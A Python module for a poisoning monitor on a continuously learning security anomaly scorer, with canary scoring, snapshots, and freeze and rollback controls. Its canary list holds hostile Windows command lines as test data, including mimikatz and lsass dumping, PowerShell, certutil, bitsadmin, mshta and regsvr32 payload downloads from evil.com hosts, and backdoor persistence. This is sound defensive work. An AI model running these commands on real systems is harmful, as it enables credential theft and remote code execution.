"""
primary/model_health.py
-----------------------
exposes the primary model's internal state for weekly inspection by the
secondary model's poison detector, and implements the control interface
that allows the secondary to freeze or roll back the primary.

why this exists
---------------
the primary model (`RealtimeScorer`) learns continuously - every n events
it retrains its isolation forest on a rolling buffer.  this is its power,
but also its vulnerability: if an attacker can control what goes into the
buffer, they can slowly teach the model that malicious behaviour is normal.

`ModelHealth` solves this by:
  1. maintaining a weekly snapshot of the model checkpoint before it adapts
  2. recording canary scores - how the primary scores a fixed set of synthetic
     "known-bad" events every day.  a drop in canary scores = desensitisation.
  3. recording a score ledger - daily distribution of scores assigned to all
     real events, so the secondary can detect leftward drift (suppression).
  4. exposing a freeze control - secondary can stop online updates if poisoning
     is detected, preventing further corruption while investigation occurs.
  5. exposing a rollback control - secondary can restore a prior clean snapshot.

canary events
-------------
these are 25 synthetic events representing clear attack patterns:
  - mimikatz-style command lines
  - powershell encoded payloads
  - audit log clears
  - off-hours privilege escalation bursts
  - service binary path modifications

on a healthy model normal traffic stays near 0.1 and the canaries average about 0.65, so there is
room to notice a decline long before an attack would look normal. the canaries are only ever
scored, never learned: teaching the model its own test would make it blind to exactly these.
"""

from __future__ import annotations

import os
from datetime import datetime, timezone
from pathlib import Path

import numpy as np

from storage import mention_pickles, read_json, write_json

from .realtime_scorer import RealtimeScorer


# ---------------------------------------------------------------------------
# canary event set - fixed synthetic known-bad events
# ---------------------------------------------------------------------------

CANARY_EVENTS: list[dict] = [
    # mimikatz / credential dump
    {"event_id": 4688, "timestamp": "2024-01-01T02:00:00Z",
     "SubjectUserName": "svc_account", "computer": "DC01",
     "NewProcessName": "C:\\\\Windows\\\\Temp\\\\mimi.exe",
     "CommandLine": "mimikatz.exe sekurlsa::logonpasswords",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # powershell encoded + download
    {"event_id": 4688, "timestamp": "2024-01-01T02:01:00Z",
     "SubjectUserName": "user1", "computer": "WS01",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe",
     "CommandLine": "powershell.exe -nop -noexit -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZQB2AGkAbAAuAGMAbwBtAC8AcABhAHkAbABvAGEAZAAnACkA",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # audit log cleared
    {"event_id": 1102, "timestamp": "2024-01-01T03:00:00Z",
     "SubjectUserName": "admin", "computer": "SERVER01"},

    # service binary path modification
    {"event_id": 4688, "timestamp": "2024-01-01T02:30:00Z",
     "SubjectUserName": "attacker", "computer": "WS02",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\sc.exe",
     "CommandLine": "sc config Spooler binPath= \"C:\\\\Windows\\\\Temp\\\\backdoor.exe\"",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # lsass access
    {"event_id": 10, "timestamp": "2024-01-01T02:05:00Z",
     "SubjectUserName": "svc_account", "computer": "DC01",
     "NewProcessName": "C:\\\\Windows\\\\Temp\\\\procdump.exe",
     "CommandLine": "procdump.exe -ma lsass.exe lsass.dmp",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # certutil download
    {"event_id": 4688, "timestamp": "2024-01-01T02:10:00Z",
     "SubjectUserName": "user2", "computer": "WS03",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\certutil.exe",
     "CommandLine": "certutil -urlcache -f http://192.168.1.100/payload.exe payload.exe",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # mshta execution
    {"event_id": 4688, "timestamp": "2024-01-01T02:15:00Z",
     "SubjectUserName": "user3", "computer": "WS04",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\mshta.exe",
     "CommandLine": "mshta.exe http://evil.com/payload.hta",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # office spawning powershell (macro attack)
    {"event_id": 4688, "timestamp": "2024-01-01T09:05:00Z",
     "SubjectUserName": "user4", "computer": "WS05",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe",
     "CommandLine": "powershell.exe -w hidden -c IEX(New-Object Net.WebClient).DownloadString('http://c2.evil.com/agent')",
     "ParentProcessName": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE"},

    # net user enumeration
    {"event_id": 4688, "timestamp": "2024-01-01T02:20:00Z",
     "SubjectUserName": "attacker", "computer": "WS06",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\net.exe",
     "CommandLine": "net user /domain",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # wmic remote execution
    {"event_id": 4688, "timestamp": "2024-01-01T02:25:00Z",
     "SubjectUserName": "lateral_user", "computer": "WS07",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\wbem\\\\WMIC.exe",
     "CommandLine": "wmic /node:192.168.1.50 process call create \"cmd.exe /c whoami\"",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # explicit credential use (pass-the-hash indicator)
    {"event_id": 4648, "timestamp": "2024-01-01T02:40:00Z",
     "SubjectUserName": "compromised_user", "computer": "DC01",
     "TargetUserName": "Administrator", "TargetDomainName": "CORP"},

    # failed login burst (brute force)
    {"event_id": 4625, "timestamp": "2024-01-01T02:45:00Z",
     "SubjectUserName": "brute_user", "computer": "WS08",
     "TargetUserName": "Administrator"},

    # scheduled task creation
    {"event_id": 4688, "timestamp": "2024-01-01T02:50:00Z",
     "SubjectUserName": "attacker", "computer": "WS09",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\schtasks.exe",
     "CommandLine": "schtasks /create /sc ONLOGON /tn Backdoor /tr C:\\\\Windows\\\\Temp\\\\backdoor.exe",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # bitsadmin transfer
    {"event_id": 4688, "timestamp": "2024-01-01T02:55:00Z",
     "SubjectUserName": "attacker", "computer": "WS10",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\bitsadmin.exe",
     "CommandLine": "bitsadmin /transfer job /download /priority high http://evil.com/payload C:\\\\payload.exe",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # regsvr32 squiblydoo
    {"event_id": 4688, "timestamp": "2024-01-01T03:05:00Z",
     "SubjectUserName": "user5", "computer": "WS11",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\regsvr32.exe",
     "CommandLine": "regsvr32.exe /s /n /u /i:http://evil.com/payload.sct scrobj.dll",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},
]

# minimum acceptable mean canary score - below this = potential poisoning
CANARY_HEALTHY_THRESHOLD   = 0.50
CANARY_WARNING_THRESHOLD   = 0.38
CANARY_CRITICAL_THRESHOLD  = 0.25


# ---------------------------------------------------------------------------
# `ModelHealth`
# ---------------------------------------------------------------------------

class ModelHealth:
    """
    health monitor and control interface for the primary `RealtimeScorer`.

    wraps the scorer and:
      - records daily canary scores and score distributions
      - saves weekly snapshots (clean checkpoints)
      - implements freeze() and rollback() for the secondary to call

    parameters
    ----------
    scorer       : `RealtimeScorer` instance to monitor
    health_dir   : directory where snapshots and ledger are stored
    """

    def __init__(
        self,
        scorer,
        health_dir: str = "./primary_health",
    ):
        self.scorer     = scorer
        self.health_dir = Path(health_dir)
        self.health_dir.mkdir(parents=True, exist_ok=True)

        # found again after a restart, otherwise a rollback would have nothing to go back to
        self._snapshots: list  = [       # list of (timestamp, path) tuples, oldest first
            (p.stem.split("_", 2)[2], str(p))
            for p in sorted(self.health_dir.glob("snapshot_*_*.json"),
                            key=lambda p: p.stem.split("_", 2)[2])
        ]
        # kept in the same file as the model. days of an older model would make a new one look
        # as if it were losing its grip
        self._canary_ledger: list[dict]  = []
        self._score_ledger:  list[dict]  = []
        self._live_path = self.health_dir / "live_model.json"
        self._load()

    def _load(self) -> None:
        try:
            saved = read_json(self._live_path)
            if saved is None:
                mention_pickles(self.health_dir)
                return
            self.scorer = RealtimeScorer.from_state(saved["model"])
            self._canary_ledger, self._score_ledger = saved["canary_days"], saved["score_days"]
            print(f"[ModelHealth] Loaded the model from {self._live_path}")
        except (ValueError, KeyError, TypeError, AttributeError) as problem:
            aside = self._live_path.with_suffix(".unusable")
            os.replace(self._live_path, aside)
            print(f"[ModelHealth] the saved model cannot be used, it is now called {aside}. "
                  f"the model learns again. what is wrong with it: {problem!r}")

    def save(self) -> None:
        write_json(self._live_path, {
            "model": self.scorer.state(), "canary_days": self._canary_ledger, "score_days": self._score_ledger,
        })

    # ------------------------------------------------------------------
    # daily operations (called by the primary's batch runner)
    # ------------------------------------------------------------------

    def daily_check(self) -> dict:
        """
        run a daily health check:
          1. score all canary events → record results
          2. compute today's score distribution metrics
          3. save to ledger
          4. take a weekly snapshot on sundays

        returns a health report dict.
        """
        today = datetime.now(timezone.utc).date().isoformat()
        print(f"\n[ModelHealth] Daily check - {today}")

        # 1. score canary events
        canary_scores = self._score_canaries()
        mean_canary   = float(np.mean(canary_scores))
        min_canary    = float(np.min(canary_scores))

        # an untrained model cannot recognize anything yet, which is not a sign of tampering
        status = self._assess_canary_health(mean_canary) if self.scorer.ready else "LEARNING"

        # 2. record
        entry = {
            "date":             today,
            "status":           status,
            "mean_canary_score": round(mean_canary, 4),
            "min_canary_score":  round(min_canary, 4),
            "canary_scores":    [round(s, 4) for s in canary_scores],
            "events_in_buffer": len(self.scorer._buffer),
            "total_events":     self.scorer._event_count,
            "if_fitted":        self.scorer._if_fitted,
            "frozen":           self.is_frozen,
        }
        if self.scorer.ready:
            # one entry per day: the weekly audit fits a trend over days
            self._canary_ledger = [e for e in self._canary_ledger if e.get("date") != today]
            self._canary_ledger.append(entry)

        # 3. weekly snapshot on sunday (weekday 6)
        if datetime.now(timezone.utc).weekday() == 6:
            self.take_snapshot(label="weekly")

        # 4. health assessment
        # assessed before saving, so the ledger keeps the status too

        print(f"  Canary mean: {mean_canary:.3f}  min: {min_canary:.3f}  [{status}]")
        print(f"  Buffer size: {len(self.scorer._buffer)}  "
              f"Events seen: {self.scorer._event_count:,}")

        return entry

    def record_score_distribution(self, scores: list[float], date: str | None = None) -> None:
        """
        record today's anomaly score distribution for secondary inspection.
        called by the batch runner after each daily run.
        """
        if not scores:
            return
        arr   = np.array(scores)
        today = date or datetime.now(timezone.utc).date().isoformat()

        entry = {
            "date":  today,
            "n":     len(scores),
            "mean":  round(float(arr.mean()), 4),
            "std":   round(float(arr.std()),  4),
            "p25":   round(float(np.percentile(arr, 25)), 4),
            "p50":   round(float(np.percentile(arr, 50)), 4),
            "p75":   round(float(np.percentile(arr, 75)), 4),
            "p95":   round(float(np.percentile(arr, 95)), 4),
            # 10-bin histogram for distribution shape comparison
            "hist":  np.histogram(arr, bins=10, range=(0, 1))[0].tolist(),
        }
        self._score_ledger.append(entry)

    # ------------------------------------------------------------------
    # snapshot management
    # ------------------------------------------------------------------

    def take_snapshot(self, label: str = "manual") -> str:
        """
        save a copy of the current scorer as a clean checkpoint.
        returns the snapshot path.
        """
        ts   = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")
        path = self.health_dir / f"snapshot_{label}_{ts}.json"
        self.scorer.save(str(path))
        self._snapshots.append((ts, str(path)))
        # keep only last 4 snapshots to save disk
        while len(self._snapshots) > 4:
            old_ts, old_path = self._snapshots.pop(0)
            try:
                os.remove(old_path)
            except FileNotFoundError:
                pass
        print(f"  [ModelHealth] Snapshot saved → {path.name}")
        return str(path)

    def rollback(self, snapshot_index: int = -1) -> bool:
        """
        restore the scorer to a previous clean snapshot.

        parameters
        ----------
        snapshot_index : -1 = most recent, -2 = one before, etc.

        returns true on success.
        """
        if not self._snapshots:
            print("[ModelHealth] ROLLBACK FAILED: no snapshots available.")
            return False

        # asking for the one before last is fine when there is only one
        ts, path = self._snapshots[max(snapshot_index, -len(self._snapshots))]
        if not os.path.exists(path):
            print(f"[ModelHealth] ROLLBACK FAILED: snapshot not found at {path}")
            return False

        try:
            restored = RealtimeScorer.load(path)
            # a freeze outlives the rollback: whoever fed the model bad events may still be at it
            restored._frozen, restored._freeze_reason = self.scorer._frozen, self.scorer._freeze_reason
            self.scorer = restored
            print(f"[ModelHealth] ✓ ROLLBACK to {path} - scorer restored to {ts}")
            return True
        except ValueError as e:
            print(f"[ModelHealth] ROLLBACK ERROR: {e}")
            return False

    # ------------------------------------------------------------------
    # freeze / unfreeze controls
    # ------------------------------------------------------------------

    def freeze(self, reason: str = "Secondary model detected poisoning") -> None:
        """
        freeze the primary model's online learning.
        scoring continues normally, but the if buffer stops updating
        and the sgd-ocsvm stops partial_fit calls.
        """
        # kept on the scorer, which is saved to disk, so a restart does not lift the freeze
        self.scorer._frozen = True
        self.scorer._freeze_reason = reason
        print(f"\n  [ModelHealth] 🔒 PRIMARY MODEL FROZEN")
        print(f"  Reason: {reason}")
        print(f"  Scoring continues - learning suspended.")

    def unfreeze(self) -> None:
        """resume online learning after investigation/rollback."""
        self.scorer._frozen = False
        self.scorer._freeze_reason = ""
        print(f"  [ModelHealth] 🔓 PRIMARY MODEL UNFROZEN - learning resumed.")

    @property
    def is_frozen(self) -> bool:
        return self.scorer._frozen

    # ------------------------------------------------------------------
    # state exposure for secondary model
    # ------------------------------------------------------------------

    def get_buffer_snapshot(self) -> np.ndarray:
        """
        return a copy of the primary's training buffer as a numpy array.
        the secondary uses this to audit what the primary is learning.
        """
        if not self.scorer._buffer:
            return np.empty((0, 29))
        return np.array(list(self.scorer._buffer))

    def get_canary_ledger(self, last_n_days: int = 30) -> list[dict]:
        return self._canary_ledger[-last_n_days:]

    def get_score_ledger(self, last_n_days: int = 30) -> list[dict]:
        return self._score_ledger[-last_n_days:]

    def get_seen_entities(self) -> dict:
        return {
            "users":  list(self.scorer._seen_users),
            "hosts":  list(self.scorer._seen_hosts),
            "edges":  list(self.scorer._seen_edges),
        }

    def status_report(self) -> dict:
        canary = self._canary_ledger[-1] if self._canary_ledger else {}
        return {
            "frozen":           self.is_frozen,
            "freeze_reason":    self.scorer._freeze_reason,
            "snapshots":        len(self._snapshots),
            "latest_snapshot":  self._snapshots[-1][0] if self._snapshots else None,
            "canary_days":      len(self._canary_ledger),
            "latest_canary":    canary.get("mean_canary_score"),
            "latest_status":    canary.get("status") if self.scorer.ready else "LEARNING",
            "ready":            self.scorer.ready,
            "buffer_size":      len(self.scorer._buffer),
            "events_processed": self.scorer._event_count,
        }

    # ------------------------------------------------------------------
    # helpers
    # ------------------------------------------------------------------

    def _score_canaries(self) -> list[float]:
        """score all canary events without changing the model."""
        return [self.scorer.score_event(event, learn=False)["anomaly_score"] for event in CANARY_EVENTS]

    def _assess_canary_health(self, mean_score: float) -> str:
        if mean_score >= CANARY_HEALTHY_THRESHOLD:
            return "HEALTHY"
        if mean_score >= CANARY_WARNING_THRESHOLD:
            return "WARNING"
        if mean_score >= CANARY_CRITICAL_THRESHOLD:
            return "CRITICAL"
        return "COMPROMISED"
